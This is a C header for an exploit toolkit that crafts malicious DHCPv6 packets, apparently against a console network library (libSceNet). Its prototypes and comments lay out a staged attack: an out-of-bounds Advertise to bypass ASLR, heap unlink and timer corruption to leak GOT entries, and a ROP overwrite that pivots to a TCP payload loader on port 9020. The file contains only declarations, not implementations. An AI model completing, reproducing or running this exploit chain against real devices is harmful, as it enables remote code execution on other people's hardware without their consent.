/* DHCPv6 packet crafters — port of poc.py + exploit.py byte builders.
 * All multi-byte DHCPv6 header/option fields are big-endian; the embedded
 * x86-64 structures (timers, fake chunks, GOT targets) are little-endian. */
#pragma once
#include "bp_bytes.h"
#include "bp_fw.h"

#define BP_DS_OFF 0x300

/* ── DHCPv6 constants ── */
#define BP_DHCP6_SOLICIT   1
#define BP_DHCP6_ADVERTISE 2
#define BP_DHCP6_REQUEST   3
#define BP_DHCP6_REPLY     7
#define BP_OPT_CLIENTID    1
#define BP_OPT_SERVERID    2
#define BP_OPT_IA_NA       3
#define BP_OPT_IA_ADDR     5
#define BP_OPT_STATUS      13
#define BP_OPT_DNS_SERVERS 23

/* Low-level builders (append into b). */
void bp_dhcp6_option(bp_buf *b, uint16_t type, const void *data, size_t len);
void bp_server_duid(uint8_t out[14]);

/* Parsing helpers over a raw DHCPv6 datagram (msg byte + 3 txid + options). */
int  bp_dhcp6_find_opt(const uint8_t *pkt, size_t len, uint16_t type,
                       const uint8_t **opt_out, size_t *optlen_out);
/* Returns 16-byte addr + pref/valid lifetimes from the first IA_ADDR in IA_NA.
 * Returns 1 on success, 0 if absent. */
int  bp_extract_ia_addr(const uint8_t *pkt, size_t len,
                        uint8_t addr_out[16], uint32_t *pref, uint32_t *valid);
/* iaid = first 4 bytes of IA_NA, or {0,0,0,1} default. */
void bp_extract_iaid(const uint8_t *pkt, size_t len, uint8_t iaid_out[4]);

/* ASLR: derive libSceNet base N from leaked unlink pointers. 0 = reject. */
uint64_t bp_derive_N(const uint8_t addr[16], uint32_t pref, uint32_t valid,
                     const bp_scenet_t *sn);

/* GOT extraction from a Request's Server ID option. Returns 1 on success. */
int  bp_extract_lc_lk(const uint8_t *pkt, size_t len, const bp_fw_t *f,
                      uint64_t *LC_out, uint64_t *LK_out);
int  bp_validate_base(uint64_t base);

/* Exchange 1: oversized Advertise (ASLR bypass). */
void bp_craft_oob_advertise(bp_buf *out, const uint8_t txid[3],
                            const uint8_t *cid, size_t cid_len,
                            const uint8_t iaid[4]);
/* Short Reply used to decline a lease between attempts. */
void bp_craft_short_reply(bp_buf *out, const uint8_t txid[3],
                          const uint8_t *cid, size_t cid_len,
                          const uint8_t iaid[4], uint32_t lifetime);

/* chunk_off used by the GOT-leak / ROP packets, from the std-option layout. */
size_t bp_compute_chunk_off(const uint8_t *cid, size_t cid_len);

/* Exchange 2: unlink + timer chain + GOT leak (one Advertise). */
typedef struct {
    size_t   timer2_cb_off;
    size_t   timer2_arg_off;
    size_t   t2_off;
    uint8_t  t2_next_prev_exp[24];
    size_t   nt_off;
    uint8_t  nt_data[48];
} bp_gotleak_t;
void bp_craft_got_leak_direct(bp_buf *out, const bp_fw_t *f, uint64_t N,
                              const uint8_t txid[3], const uint8_t *cid,
                              size_t cid_len, const uint8_t iaid[4],
                              bp_gotleak_t *info);

/* Exchange 3b: ROP overwrite → TCP pivot loader (:9020). chunk_off is 0 and
 * txid all-zero in the standalone flow, matching exploit.main. */
void bp_craft_rop_overwrite(bp_buf *out, const bp_fw_t *f, uint64_t N,
                            uint64_t LC, uint64_t LK, size_t chunk_off,
                            size_t timer2_cb_off, size_t timer2_arg_off,
                            const uint8_t txid[3], const uint8_t *cid,
                            size_t cid_len, const uint8_t iaid[4],
                            const bp_gotleak_t *preserve);

/* poc.py notification-only exploit (Exchange 2 variant). */
void bp_craft_exploit_notif(bp_buf *out, const bp_fw_t *f, uint64_t N,
                            const uint8_t txid[3], const uint8_t *cid,
                            size_t cid_len, const uint8_t iaid[4],
                            const char *message);
